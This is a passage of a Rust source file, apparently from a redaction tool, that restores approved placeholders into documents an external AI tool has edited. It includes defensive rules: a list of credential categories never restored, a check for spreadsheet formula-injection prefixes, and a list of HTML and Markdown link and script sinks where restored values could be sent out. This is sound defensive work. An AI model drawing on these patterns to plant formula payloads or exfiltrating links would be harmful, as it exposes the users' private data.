//! The restoration engine (TRD 1.4 section 46).
//!
//! Two logical operations with separate validation policies:
//!
//! * strict restoration — the existing `commands::recovery::restore_document` path,
//!   which requires the sanitised document hash to match (TRD 1.4 section 44.1).
//! * [`ai_assisted_restore`] — restoration of approved placeholders into a
//!   document an external AI tool has modified. The sanitised hash is treated
//!   as provenance only: the returned document is expected to have changed
//!   (TRD 1.4 section 44.2).
//!
//! The returned document and the original source are never overwritten; the
//! restored document is written to a separate output, and the output is
//! reopened and verified before success is reported (TRD 1.4 sections 46.2
//! and 46.3).

use std::collections::{HashMap, HashSet};
use std::path::Path;

use serde::{Deserialize, Serialize};

use crate::engine::pipeline::CancelToken;
use crate::error::{RedactifyError, Result};
use crate::formats::traits::TaggedReplacement;
use crate::formats::{select_adapter, select_rehydration_adapter, ContentSegment};
use crate::reconciliation::{self, PlaceholderStatus, ReconciliationReport};
use crate::recovery::RecoveryPayload;

/// Labels whose values need a second, separate approval before they are
/// rehydrated (TRD 1.4 section 46.6 item 3): account
/// and card numbers, government identifiers, credentials, amounts, and the
/// high-risk Legal labels.
pub const HIGH_RISK_LABELS: &[&str] = &[
    "ACCOUNT",
    "BSB",
    "IBAN",
    "CARD-NO",
    "AU-TFN",
    "SSN",
    "AU-ABN",
    "PASSWORD",
    "API-KEY",
    "TOKEN",
    "PRIVATE-KEY",
    "CONNECTION-STRING",
    "PRIVILEGE",
    "WORK-PRODUCT",
    "AMOUNT",
];

/// Categories never reconstructed by rehydration, whatever the user approves
/// (TRD 1.4 section 46.6 item 4, `rehydration_eligible`; DEV-2):
/// credentials. They stay as tags and the review shows them as not
/// restorable.
pub const INELIGIBLE_LABELS: &[&str] = &[
    "PASSWORD",
    "API-KEY",
    "TOKEN",
    "SECRET",
    "PRIVATE-KEY",
    "CONNECTION-STRING",
];

/// Whether a category may be reconstructed at all (section 46.6 item 4).
pub fn is_rehydration_eligible(category: &str) -> bool {
    !INELIGIBLE_LABELS
        .iter()
        .any(|label| label.eq_ignore_ascii_case(category))
}

/// Whether a category is high-risk: by the fixed table, or because the user
/// marked it so in this review (TRD 1.4 section 46.6 item 3).
pub fn is_high_risk(category: &str, marked: &[String]) -> bool {
    HIGH_RISK_LABELS
        .iter()
        .any(|label| label.eq_ignore_ascii_case(category))
        || marked
            .iter()
            .any(|label| label.eq_ignore_ascii_case(category))
}

/// The user's category approvals for one rehydration (TRD 1.4 section 46.6
/// items 2 and 3; DEV-2). Names categories only, never values. The default
/// approves nothing, so a caller that sends no approval restores nothing.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(default)]
pub struct RestorationApproval {
    /// Categories whose tags may be reconstructed.
    pub categories: Vec<String>,
    /// High-risk categories given their separate approval. Each must also be
    /// in `categories`.
    pub high_risk_categories: Vec<String>,
    /// Categories the user marked high-risk in this review, in addition to
    /// [`HIGH_RISK_LABELS`].
    pub marked_high_risk: Vec<String>,
    /// Token-group approval (section 46.6 item 2): placeholders inside
    /// an approved category that the user unticked. They stay as tags.
    pub excluded_placeholders: Vec<String>,
    /// Single occurrences the user kept as tags (TRD 1.4 section 40.4;
    /// DEF-13 option A): a tag the external tool used for two
    /// meanings can be restored in one place and left in another.
    pub excluded_occurrences: Vec<OccurrenceRef>,
}

/// One occurrence of a tag in the returned document: the tag and its
/// position among that tag's occurrences in document order, from 0 (the
/// order of the review excerpts).
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct OccurrenceRef {
    pub placeholder: String,
    pub index: usize,
}

impl RestorationApproval {
    /// Approve every category in a mapping, high-risk ones included. For
    /// harnesses and tests that exercise restoration mechanics, never for the
    /// interface.
    pub fn all(payload: &RecoveryPayload) -> Self {
        let mut categories: Vec<String> = payload
            .placeholder_mapping
            .iter()
            .flat_map(|mapping| {
                mapping
                    .entities
                    .iter()
                    .map(|entity| entity.category.clone())
            })
            .collect();
        categories.sort();
        categories.dedup();
        Self {
            high_risk_categories: categories.clone(),
            categories,
            marked_high_risk: Vec::new(),
            excluded_placeholders: Vec::new(),
            excluded_occurrences: Vec::new(),
        }
    }

    /// Whether an entity of `category` is approved for reconstruction.
    fn allows(&self, category: &str) -> bool {
        let named = |list: &[String]| list.iter().any(|c| c.eq_ignore_ascii_case(category));
        named(&self.categories)
            && (!is_high_risk(category, &self.marked_high_risk)
                || named(&self.high_risk_categories))
    }
}

/// A user's decision about one placeholder (TRD 1.4 section 46.4).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ConflictDecision {
    ConfirmAssociation,
    RejectAssociation,
    LeaveUnresolved,
    ExcludeFromRestoration,
}

/// One decision the frontend sends. It names placeholders, never original
/// values: the backend resolves approved identifiers against the
/// authenticated recovery mapping (TRD 1.4 section 46.4).
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct RestorationDecision {
    pub placeholder: String,
    #[serde(default)]
    pub candidate: Option<String>,
    pub decision: ConflictDecision,
}

/// The overall restoration outcome (TRD 1.4 section 46.5).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum RestorationStatus {
    Complete,
    CompleteWithWarnings,
    Partial,
    Failed,
    Cancelled,
}

/// How one decision was applied, recorded in the report
/// (TRD 1.4 section 46.4: all decisions are included).
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct RestorationDecisionRecord {
    pub placeholder: String,
    pub decision: ConflictDecision,
    pub applied: bool,
    pub restored_occurrences: usize,
}

/// The restoration report (PRD FR-025).
///
/// Safe to send to the frontend: identifiers name kinds of values, never the
/// values themselves.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct RestorationReport {
    pub recovery_id: String,
    pub document_id: String,
    pub format: String,
    pub expected_placeholders: usize,
    pub found_placeholders: usize,
    pub missing_placeholders: usize,
    pub unknown_placeholders: usize,
    pub altered_placeholders: usize,
    pub duplicated_occurrences: usize,
    pub restored_entities: usize,
    pub restored_occurrences: usize,
    pub unresolved_entities: usize,
    pub excluded_entities: usize,
    /// Restorable entities left as tags because their category was not
    /// approved (TRD 1.4 section 46.6, DEV-2).
    #[serde(default)]
    pub unapproved_entities: usize,
    /// Restorable entities left as tags because their category is never
    /// eligible (section 46.6 item 4).
    #[serde(default)]
    pub ineligible_entities: usize,
    /// Tags that occur more often than the mapping recorded (section 46.6
    /// item 6: "extra" entries).
    #[serde(default)]
    pub extra_occurrences: Vec<ExtraOccurrence>,
    pub verification_passed: bool,
    /// RST-003 when the restored output did not verify (TRD 1.4 section 68).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub diagnostic: Option<String>,
    pub status: RestorationStatus,
    pub warnings: Vec<String>,
    pub decisions: Vec<RestorationDecisionRecord>,
    pub reconciliation: ReconciliationReport,
    /// Images and document-properties parts put back (TRD 43.4), and any
    /// left alone because the returned document changed them.
    #[serde(default)]
    pub parts: crate::recovery::PartsOutcome,
}

/// A tag found more often than recorded (TRD 1.4 section 46.6 item 6).
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ExtraOccurrence {
    pub placeholder: String,
    pub expected: usize,
    pub actual: usize,
}

/// Rehydration covers the rated formats (TRD 37.5): every other format, such as
/// an image, fails closed with a code the interface can name.
/// Segment kinds a restored value must not enter (F30, F28, F32): opening the
/// restored file can send their contents to a server.
fn is_exfiltration_sink(segment_type: &str) -> bool {
    matches!(
        segment_type,
        "html_url" | "html_script" | "html_attribute" | "markdown_url"
    )
}

/// True when an adapter's format name and a recorded extension name the same
/// format. The container records the extension (`md`, `htm`), the adapter its
/// own name (`markdown`, `html`), so a `.md` file could never be restored.
fn same_format(adapter: &str, recorded: &str) -> bool {
    let canonical = |name: &str| match name.to_ascii_lowercase().as_str() {
        "md" => "markdown".to_string(),
        "htm" => "html".to_string(),
        other => other.to_string(),
    };
    canonical(adapter) == canonical(recorded)
}

pub fn ensure_rehydration_format(format_name: &str) -> Result<()> {
    const FIRST_RELEASE: [&str; 10] = [
        "docx", "txt", "md", "markdown", "csv", "json", "html", "pptx", "xlsx", "pdf",
    ];
    if FIRST_RELEASE
        .iter()
        .any(|supported| supported.eq_ignore_ascii_case(format_name))
    {
        Ok(())
    } else {
        Err(RedactifyError::RehydrationFormatNotSupported)
    }
}

/// The gate by file name, applied before any adapter is built or any
/// document opened (TRD 1.4 sections 37.5 and 38.3; DEV-15). The
/// extension names the format the job would use; an unrated or unknown one is
/// refused with `REHYDRATION_FORMAT_NOT_SUPPORTED`. The adapter's own format
/// is checked again after opening, because content decides the adapter.
pub fn ensure_rehydration_path(path: &Path) -> Result<()> {
    let extension = path
        .extension()
        .and_then(|value| value.to_str())
        .unwrap_or("");
    match crate::formats::format_name_for_extension(extension) {
        Some(format) => ensure_rehydration_format(format),
        None => Err(RedactifyError::RehydrationFormatNotSupported),
    }
}

/// Whether a job on `input` may be rehydration-capable (TRD 37.5, DEV-15): its
/// extension and its content must both name a rated format.
pub fn is_rehydration_rated(input: &Path) -> bool {
    ensure_rehydration_path(input).is_ok()
        && select_adapter(input)
            .map(|adapter| ensure_rehydration_format(adapter.format_name()).is_ok())
            .unwrap_or(false)
}

/// Restore approved placeholders into a document an external AI tool
/// modified (TRD 1.4 sections 44.2 and 46.2).
///
/// The reconciliation is re-run here, so the decisions are validated against
/// exactly the analysis the restoration acts on. The restored document is
/// written to `output`, which must differ from `returned`; both inputs are
/// left untouched.
pub fn ai_assisted_restore(
    returned: &Path,
    output: &Path,
    payload: &RecoveryPayload,
    decisions: &[RestorationDecision],
    approval: &RestorationApproval,
    cancel: &CancelToken,
) -> Result<RestorationReport> {
    // TRD 46.5 (DEV-20): a cancellation is a report, not an error. The
    // inner run stops before anything is written, so nothing needs undoing.
    match restore_run(returned, output, payload, decisions, approval, cancel) {
        Err(RedactifyError::Cancelled) => Ok(cancelled_report(payload)),
        other => other,
    }
}

/// The report of a cancelled restoration: nothing restored, nothing written.
fn cancelled_report(payload: &RecoveryPayload) -> RestorationReport {
    let expected = payload
        .placeholder_mapping
        .as_ref()
        .map_or(0, |mapping| mapping.entities.len());
    RestorationReport {
        recovery_id: payload.recovery_id.clone().unwrap_or_default(),
        document_id: payload.document.document_id.clone().unwrap_or_default(),
        format: payload.document.original_format.clone(),
        expected_placeholders: expected,
        found_placeholders: 0,
        missing_placeholders: 0,
        unknown_placeholders: 0,
        altered_placeholders: 0,
        duplicated_occurrences: 0,
        restored_entities: 0,
        restored_occurrences: 0,
        unresolved_entities: expected,
        excluded_entities: 0,
        unapproved_entities: 0,
        ineligible_entities: 0,
        extra_occurrences: Vec::new(),
        verification_passed: false,
        // Cancelled: nothing was written, so nothing failed to verify.
        diagnostic: None,
        status: RestorationStatus::Cancelled,
        warnings: vec!["The restoration was cancelled. Nothing was written.".to_string()],
        decisions: Vec::new(),
        reconciliation: ReconciliationReport {
            recovery_id: payload.recovery_id.clone().unwrap_or_default(),
            document_id: payload.document.document_id.clone().unwrap_or_default(),
            total_expected_placeholders: expected,
            exact_matches: 0,
            missing_placeholders: 0,
            unknown_placeholders: 0,
            altered_placeholders: 0,
            duplicated_occurrences: 0,
            ambiguous_placeholders: 0,
            unsupported_locations: 0,
            results: Vec::new(),
            status: reconciliation::ReconciliationStatus::Blocked,
            warnings: Vec::new(),
            // A cancelled restoration is not an association failure.
            diagnostic: None,
            job_nonce: payload.job_nonce.clone(),
            residual_warnings: None,
        },
        parts: Default::default(),
    }
}

fn restore_run(
    returned: &Path,
    output: &Path,
    payload: &RecoveryPayload,
    decisions: &[RestorationDecision],
    approval: &RestorationApproval,
    cancel: &CancelToken,
) -> Result<RestorationReport> {
    // TRD 1.4 section 44.2 steps 1-3: the container was authenticated and
    // schema-validated on load; the mode check is repeated here because this
    // function is the security boundary for restoration, not the caller.
    // Formats 3 and 4 both carry a rehydration mapping.
    if !matches!(
        payload.format_version,
        crate::recovery::REHYDRATION_PAYLOAD_VERSION | crate::recovery::V4_PAYLOAD_VERSION
    ) || payload.recovery_mode != crate::recovery::RecoveryMode::RehydrationCapable
    {
        return Err(RedactifyError::InvalidRecoveryFile);
    }
    let mapping = payload
        .placeholder_mapping
        .as_ref()
        .ok_or(RedactifyError::InvalidRecoveryFile)?;

    ensure_rehydration_path(returned)?;
    if let (Ok(a), Ok(b)) = (dunce::canonicalize(returned), dunce::canonicalize(output)) {
        if a == b {
            // Overwriting the returned document would destroy the user's only
            // copy of the AI's work (TRD 1.4 section 76 constraint 11).
            return Err(RedactifyError::PathNotPermitted);
        }
    }

    // TRD 1.4 section 44.2 step 4: the returned document's format must match
    // the one the container was written for.
    let mut adapter = select_rehydration_adapter(returned)?;
    if !same_format(adapter.format_name(), &payload.document.original_format) {
        return Err(RedactifyError::RecoveryFormatMismatch);
    }
    adapter.open()?;
    ensure_rehydration_format(adapter.format_name())?;
    let segments = adapter.segments();
    let unsupported = adapter.unsupported_content();

    // TRD 1.4 sections 46.2 and 46.4: reconciliation first, then validation
    // of the user's decisions against it.
    let mut reconciliation_report =
        reconciliation::analyse_cancellable(&segments, &unsupported, payload, cancel)?;
    // DEF-14 (TRD 44.3): a document marked by another job is refused outright.
    if reconciliation::apply_marker(&mut reconciliation_report, returned, payload)? {
        return Err(RedactifyError::InvalidRestorationRequest(
            "the returned document belongs to a different Redactify job".to_string(),
        ));
    }
    let results_by_placeholder: HashMap<&str, &reconciliation::PlaceholderReconciliationResult> =
        reconciliation_report
            .results
            .iter()
            .map(|result| (result.placeholder.as_str(), result))
            .collect();
    let entities_by_placeholder: HashSet<&str> = mapping
        .entities
        .iter()
        .map(|entity| entity.placeholder.as_str())
        .collect();

    // TRD 1.4 section 46.6 (DEV-2): an approval may only name categories the
    // authenticated mapping holds, and a high-risk approval only a category
    // that is itself approved. A forged or stale approval is refused.
    let known_category = |category: &str| {
        mapping
            .entities
            .iter()
            .any(|entity| entity.category.eq_ignore_ascii_case(category))
    };
    for category in approval
        .categories
        .iter()
        .chain(&approval.high_risk_categories)
        .chain(&approval.marked_high_risk)
    {
        if !known_category(category) {
            return Err(RedactifyError::InvalidRestorationRequest(
                "an approval names a category the recovery mapping does not contain".to_string(),
            ));
        }
    }
    if approval
        .excluded_placeholders
        .iter()
        .any(|placeholder| !entities_by_placeholder.contains(placeholder.as_str()))
    {
        return Err(RedactifyError::InvalidRestorationRequest(
            "an exclusion names a placeholder the recovery mapping does not contain".to_string(),
        ));
    }
    for category in &approval.high_risk_categories {
        if !approval
            .categories
            .iter()
            .any(|c| c.eq_ignore_ascii_case(category))
        {
            return Err(RedactifyError::InvalidRestorationRequest(
                "a high-risk approval names a category that is not approved".to_string(),
            ));
        }
    }

    let mut seen: HashSet<&str> = HashSet::new();
    for decision in decisions {
        // A decision names something the mapping does not know — an unknown
        // token, a typo, or a forged identifier — and is refused rather than
        // silently ignored (TRD 1.4 section 46.4).
        if !entities_by_placeholder.contains(decision.placeholder.as_str()) {
            return Err(RedactifyError::InvalidRestorationRequest(
                "a decision names a placeholder the recovery mapping does not contain".to_string(),
            ));
        }
        if !seen.insert(decision.placeholder.as_str()) {
            return Err(RedactifyError::InvalidRestorationRequest(
                "a placeholder was decided more than once".to_string(),
            ));
        }
        let result = results_by_placeholder
            .get(decision.placeholder.as_str())
            .expect("every mapped entity has a result");
        if let Some(candidate) = &decision.candidate {
            // The candidate must be one the reconciliation reported: the
            // frontend cannot invent an association.
            if !result.candidate_matches.contains(candidate) {
                return Err(RedactifyError::InvalidRestorationRequest(
                    "a decision names a candidate the reconciliation did not report".to_string(),
                ));
            }
        }
        // TRD 46.4 (DEV-16): Confirm and Reject answer one question,
        // "is this candidate the altered tag?", so they are accepted only for
        // an Altered placeholder with exactly one candidate. LeaveUnresolved
        // and ExcludeFromRestoration stay valid for any status.
        if matches!(
            decision.decision,
            ConflictDecision::ConfirmAssociation | ConflictDecision::RejectAssociation
        ) && !(result.status == PlaceholderStatus::Altered && result.candidate_matches.len() == 1)
            // An ambiguous confirmation keeps its own, more specific refusal below.
            && !(result.status == PlaceholderStatus::Ambiguous
                && decision.decision == ConflictDecision::ConfirmAssociation)
        {
            return Err(RedactifyError::InvalidRestorationRequest(
                "confirm or reject applies only to an altered placeholder with one candidate"
                    .to_string(),
            ));
        }
        match (result.status, decision.decision) {
            // Ambiguous candidates must remain unresolved; a confirmation of
            // one is refused outright (TRD 1.4 section 45.6).
            (PlaceholderStatus::Ambiguous, ConflictDecision::ConfirmAssociation) => {
                return Err(RedactifyError::InvalidRestorationRequest(
                    "an ambiguous placeholder must remain unresolved".to_string(),
                ))
            }
            // An altered identifier is only restored with an explicit
            // confirmation of a reported candidate.
            (PlaceholderStatus::Altered, ConflictDecision::ConfirmAssociation)
                if decision.candidate.is_none() =>
            {
                return Err(RedactifyError::InvalidRestorationRequest(
                    "an altered placeholder needs a confirmed candidate".to_string(),
                ))
            }
            _ => {}
        }
    }

    // Build the restoration plan: which text token is replaced by which
    // entity's original value (TRD 1.4 section 46.3).
    //
    // Exact matches and reported additional occurrences of a valid exact
    // mapping are restorable (TRD 1.4 section 45.7). Missing and unsupported
    // locations are never restored. Altered identifiers only with an
    // explicit confirmation. Unknown identifiers are never restored.
    struct Approved {
        /// The text token to search for: the placeholder, or the confirmed
        /// candidate of an altered identifier.
        token: String,
        placeholder: String,
    }
    let mut approved: Vec<Approved> = Vec::new();
    let mut excluded = 0usize;
    let mut unapproved = 0usize;
    let mut ineligible = 0usize;
    for entity in mapping.entities.iter() {
        let placeholder = entity.placeholder.as_str();
        let result = results_by_placeholder
            .get(placeholder)
            .expect("every mapped entity has a result");
        let decision = decisions.iter().find(|d| d.placeholder == placeholder);
        let restorable = matches!(
            result.status,
            PlaceholderStatus::ExactMatch | PlaceholderStatus::DuplicateOccurrence
        );
        let confirmed_altered = result.status == PlaceholderStatus::Altered
            && decision.is_some_and(|d| d.decision == ConflictDecision::ConfirmAssociation);

        let mut keep = restorable || confirmed_altered;
        // Section 46.6 item 4: an ineligible category is never
        // reconstructed, approved or not.
        if keep && !is_rehydration_eligible(&entity.category) {
            ineligible += 1;
            continue;
        }
        // Section 46.6 item 2: a placeholder the user unticked inside
        // an approved category stays a tag.
        if keep
            && approval
                .excluded_placeholders
                .iter()
                .any(|excluded_placeholder| excluded_placeholder == placeholder)
        {
            excluded += 1;
            continue;
        }
        // TRD 1.4 section 46.6: a recognised tag is not authorisation to
        // disclose. Without its category approval (and, for a high-risk
        // category, the separate approval) it stays a tag.
        if keep && !approval.allows(&entity.category) {
            let declined =
                decision.is_some_and(|d| d.decision != ConflictDecision::ConfirmAssociation);
            if declined {
                if decision.is_some_and(|d| d.decision == ConflictDecision::ExcludeFromRestoration)
                {
                    excluded += 1;
                }
            } else {
                unapproved += 1;
            }
            continue;
        }
        if keep {
            if let Some(d) = decision {
                if matches!(
                    d.decision,
                    ConflictDecision::RejectAssociation
                        | ConflictDecision::LeaveUnresolved
                        | ConflictDecision::ExcludeFromRestoration
                ) {
                    keep = false;
                }
            }
        }
        if !keep {
            // Missing, unsupported, unresolved, rejected and excluded entities
            // stay as the returned document has them
            // (TRD 1.4 section 46.3).
            if decision.is_some_and(|d| d.decision == ConflictDecision::ExcludeFromRestoration) {
                excluded += 1;
            }
            continue;
        }

        let token = if result.status == PlaceholderStatus::Altered {
            decision
                .and_then(|d| d.candidate.clone())
                .expect("confirmed altered entities carry a validated candidate")
        } else {
            placeholder.to_string()
        };
        approved.push(Approved {
            token,
            placeholder: placeholder.to_string(),
        });
    }

    // TRD 40.4: an excluded occurrence must name an approved tag and one of its
    // occurrences in this document; anything else is refused, not ignored.
    for occurrence in &approval.excluded_occurrences {
        let Some(item) = approved
            .iter()
            .find(|item| item.placeholder == occurrence.placeholder)
        else {
            return Err(RedactifyError::InvalidRestorationRequest(
                "an excluded occurrence names a placeholder that is not being restored".to_string(),
            ));
        };
        let total: usize = segments
            .iter()
            .map(|segment| find_occurrences(&segment.content, &item.token).len())
            .sum();
        if occurrence.index >= total {
            return Err(RedactifyError::InvalidRestorationRequest(
                "an excluded occurrence is outside the placeholder's occurrences".to_string(),
            ));
        }
    }
    let kept_occurrence = |placeholder: &str, index: usize| {
        approval
            .excluded_occurrences
            .iter()
            .any(|occurrence| occurrence.placeholder == placeholder && occurrence.index == index)
    };
    let mut seen_occurrences: HashMap<String, usize> = HashMap::new();
    // C39 (owner decision, option A): a CSV cell that a spreadsheet would run
    // as a formula keeps its tags, so a restored value cannot feed it.
    let mut formula_kept: HashMap<String, usize> = HashMap::new();
    let mut sink_kept: HashMap<String, usize> = HashMap::new();

    // Apply the replacements segment by segment (TRD 1.4 section 46.2).
    //
    // A cancelled job stops before anything is written, so the returned
    // document is never half-restored and the inputs are never touched
    // (TRD 1.4 section 46.4).
    struct SegmentPlan {
        segment_id: String,
        replacements: Vec<TaggedReplacement>,
        text: String,
    }
    let mut segment_plans: Vec<SegmentPlan> = Vec::new();
    let mut restored_tokens: HashSet<String> = HashSet::new();
    for segment in &segments {
        cancel.check()?;
        let mut replacements: Vec<TaggedReplacement> = Vec::new();
        for item in &approved {
            let fallback = entity_original(mapping, &item.placeholder)
                .expect("approved tokens come from mapped entities");
            // The originals this entity recorded in THIS segment, in document
            // order. An entity groups occurrences by normalised value,
            // so `Proposal` and `proposal` can share one placeholder; the k-th
            // occurrence found here takes the k-th recorded original, so each
            // comes back with its own case (TRD 1.4 section 41.2). An extra
            // occurrence the AI tool added, or a container written before
            // occurrences carried their text, uses the entity's value.
            let recorded: Vec<&str> =
                occurrence_originals(mapping, &item.placeholder, &segment.segment_id);
            for (k, (start, end)) in find_occurrences(&segment.content, &item.token)
                .into_iter()
                .enumerate()
            {
                let seen = seen_occurrences
                    .entry(item.placeholder.clone())
                    .or_default();
                let index = *seen;
                *seen += 1;
                if kept_occurrence(&item.placeholder, index) {
                    continue;
                }
                if segment.segment_type == "csv_cell"
                    && segment
                        .content
                        .trim_start()
                        .starts_with(['=', '+', '-', '@'])
                {
                    *formula_kept.entry(item.placeholder.clone()).or_default() += 1;
                    continue;
                }
                // F30, F28: a URL, a script or a markup attribute can send a
                // value out when the restored file is opened; the tag stays.
                if is_exfiltration_sink(&segment.segment_type) {
                    *sink_kept.entry(item.placeholder.clone()).or_default() += 1;
                    continue;
                }
                replacements.push(TaggedReplacement {
                    value: item.token.clone(),
                    replacement: recorded.get(k).copied().unwrap_or(fallback).to_string(),
                    start,
                    end,
                });
                restored_tokens.insert(item.placeholder.clone());
            }
        }
        if replacements.is_empty() {
            continue;
        }
        replacements.sort_by_key(|entry| entry.start);
        // Apply right to left so earlier offsets stay valid.
        let mut text = segment.content.clone();
        for entry in replacements.iter().rev() {
            text.replace_range(entry.start..entry.end, &entry.replacement);
        }
        segment_plans.push(SegmentPlan {
            segment_id: segment.segment_id.clone(),
            replacements,
            text,
        });
    }

    let restored_occurrences: usize = segment_plans
        .iter()
        .map(|plan| plan.replacements.len())
        .sum();
    let restored_entities = restored_tokens.len();

    cancel.check()?;

    // Nothing was approved: writing a copy of the returned document would
    // look like a restoration that did something it did not. No output is
    // written, and the report says so (TRD 1.4 section 46.5).
    let nothing_restored = segment_plans.is_empty();
    if !nothing_restored {
        if let Some(parent) = output.parent() {
            std::fs::create_dir_all(parent)?;
        }
        for plan in &segment_plans {
            // Written through the RESTORE path, not the redaction one: a
            // placeholder wider than its value was written in its own smaller
            // run (the fit), and only `restore_segment` undoes that, so each
            // value comes back at its original font and size. The pairs are in
            // document order, so the k-th pair for a placeholder is its k-th
            // occurrence, matching the offsets planned above.
            let pairs: Vec<crate::formats::RestorePair> = plan
                .replacements
                .iter()
                .map(|entry| crate::formats::RestorePair {
                    tag: entry.value.clone(),
                    original: entry.replacement.clone(),
                })
                .collect();
            adapter.restore_segment(&plan.segment_id, &plan.text, &pairs)?;
        }
        adapter.save(output)?;
    }
    // The original images and properties parts the job changed (TRD 43.4).
    // Only a part the returned document still holds exactly as redaction wrote
    // it is put back; one the external tool changed is left and reported.
    let parts = if nothing_restored {
        crate::recovery::PartsOutcome::default()
    } else {
        crate::recovery::parts::write_back(
            output,
            payload.original_parts.as_deref().unwrap_or(&[]),
        )?
    };
    // DEF-14 (TRD 44.3): the restored document is the original; it carries no
    // provenance marker.
    if !nothing_restored {
        crate::recovery::marker::strip(output)?;
    }

    // TRD 1.4 section 46.2: reopen the restored document and verify it.
    // Restored placeholders must be gone, apart from excluded occurrences. An
    // unrestored one must keep every copy it had.
    let restored_segments: Vec<ContentSegment> = if nothing_restored {
        Vec::new()
    } else {
        let mut reopened = select_rehydration_adapter(output)?;
        reopened.open()?;
        reopened.segments()
    };
    let mut verification_passed = true;
    // A restored tag must be gone, except the occurrences the user kept
    // (TRD 40.4): exactly that many remain.
    for item in &approved {
        let kept = approval
            .excluded_occurrences
            .iter()
            .filter(|o| o.placeholder == item.placeholder)
            .count()
            + formula_kept.get(&item.placeholder).copied().unwrap_or(0)
            + sink_kept.get(&item.placeholder).copied().unwrap_or(0);
        let remaining: usize = restored_segments
            .iter()
            .map(|segment| find_occurrences(&segment.content, &item.token).len())
            .sum();
        if !restored_segments.is_empty() && remaining != kept {
            verification_passed = false;
        }
    }
    if !restored_segments.is_empty() {
        // An unresolved placeholder vanishing means something else removed
        // it; the document no longer matches the decisions recorded here.
        for entity in &mapping.entities {
            let was_restored = restored_tokens.contains(&entity.placeholder);
            if was_restored {
                continue;
            }
            let returned: usize = segments
                .iter()
                .map(|segment| find_occurrences(&segment.content, &entity.placeholder).len())
                .sum();
            let restored: usize = restored_segments
                .iter()
                .map(|segment| find_occurrences(&segment.content, &entity.placeholder).len())
                .sum();
            if !unrestored_tag_intact(returned, restored) {
                verification_passed = false;
            }
        }
    }

    let records: Vec<RestorationDecisionRecord> = mapping
        .entities
        .iter()
        .map(|entity| {
            let decision = decisions
                .iter()
                .find(|d| d.placeholder == entity.placeholder)
                .map(|d| d.decision)
                .unwrap_or(ConflictDecision::LeaveUnresolved);
            let applied = restored_tokens.contains(&entity.placeholder);
            let restored_occurrences = segment_plans
                .iter()
                .map(|plan| {
                    plan.replacements
                        .iter()
                        .filter(|entry| {
                            approved.iter().any(|item| {
                                item.placeholder == entity.placeholder && entry.value == item.token
                            })
                        })
                        .count()
                })
                .sum();
            RestorationDecisionRecord {
                placeholder: entity.placeholder.clone(),
                decision,
                applied,
                restored_occurrences,
            }
        })
        .collect();

    let mut warnings = reconciliation_report.warnings.clone();
    // C38 (D-177): the returned workbook is untrusted and the restored copy
    // holds the originals, so any formula in it is flagged before opening.
    if returned
        .extension()
        .is_some_and(|e| e.eq_ignore_ascii_case("xlsx"))
        && workbook_has_formulas(returned)
    {
        warnings.push(
            "The returned workbook contains formulas. Check that the AI tool added none before \
             opening the restored file: a formula can send restored values to the internet."
                .to_string(),
        );
    }
    if !formula_kept.is_empty() {
        warnings.push(
            "A placeholder inside a formula cell was not restored; its tag was left in place."
                .to_string(),
        );
    }
    if !sink_kept.is_empty() {
        warnings.push(
            "A placeholder inside a link, a script or a markup attribute was not restored; its tag \
             was left in place, because opening the file could send the value out."
                .to_string(),
        );
    }
    if nothing_restored {
        warnings
            .push("No placeholder was restored, so no restored document was written.".to_string());
    }
    let unresolved_entities = mapping.entities.len() - restored_entities;
    let status = if !verification_passed {
        RestorationStatus::Failed
    } else if unresolved_entities == 0 && warnings.is_empty() {
        RestorationStatus::Complete
    } else if unresolved_entities == 0 {
        RestorationStatus::CompleteWithWarnings
    } else {
        RestorationStatus::Partial
    };

    let extra_occurrences: Vec<ExtraOccurrence> = reconciliation_report
        .results
        .iter()
        .filter(|result| result.actual_occurrences > result.expected_occurrences)
        .map(|result| ExtraOccurrence {
            placeholder: result.placeholder.clone(),
            expected: result.expected_occurrences,
            actual: result.actual_occurrences,
        })
        .collect();
    Ok(RestorationReport {
        recovery_id: payload.recovery_id.clone().unwrap_or_default(),
        document_id: payload.document.document_id.clone().unwrap_or_default(),
        format: payload.document.original_format.clone(),
        expected_placeholders: mapping.entities.len(),
        found_placeholders: reconciliation_report.total_expected_placeholders
            - reconciliation_report.missing_placeholders
            - reconciliation_report.unsupported_locations,
        missing_placeholders: reconciliation_report.missing_placeholders,
        unknown_placeholders: reconciliation_report.unknown_placeholders,
        altered_placeholders: reconciliation_report.altered_placeholders,
        duplicated_occurrences: reconciliation_report.duplicated_occurrences,
        restored_entities,
        restored_occurrences,
        unresolved_entities,
        excluded_entities: excluded,
        unapproved_entities: unapproved,
        ineligible_entities: ineligible,
        extra_occurrences,
        verification_passed,
        diagnostic: (!nothing_restored && !verification_passed).then(|| "RST-003".to_string()),
        status,
        warnings,
        decisions: records,
        reconciliation: reconciliation_report,
        parts,
    })
}

/// Characters of returned-document text kept on each side of a tag in a
/// preview excerpt, and excerpts kept per tag (TRD 1.4 section 46.6 item 1:
/// a bounded context window).
pub const EXCERPT_CHARS: usize = 40;
/// The most masked excerpts shown for one proposed substitution (TRD 46.6).
pub const MAX_EXCERPTS: usize = 3;

/// One proposed substitution, safe for the interface (TRD 1.4 section 46.6
/// items 1 and 5). The value is masked: its first character and its length
/// cross the IPC boundary, nothing else.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct PreviewItem {
    pub placeholder: String,
    pub status: PlaceholderStatus,
    pub expected_occurrences: usize,
    pub actual_occurrences: usize,
    pub masked_value: String,
    pub value_length: usize,
    /// Returned-document text around each occurrence of the tag. It is the
    /// external system's output as received, so it can contain real values that
    /// system kept or added.
    pub excerpts: Vec<String>,
}

/// The proposed substitutions of one category.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct PreviewGroup {
    pub category: String,
    pub high_risk: bool,
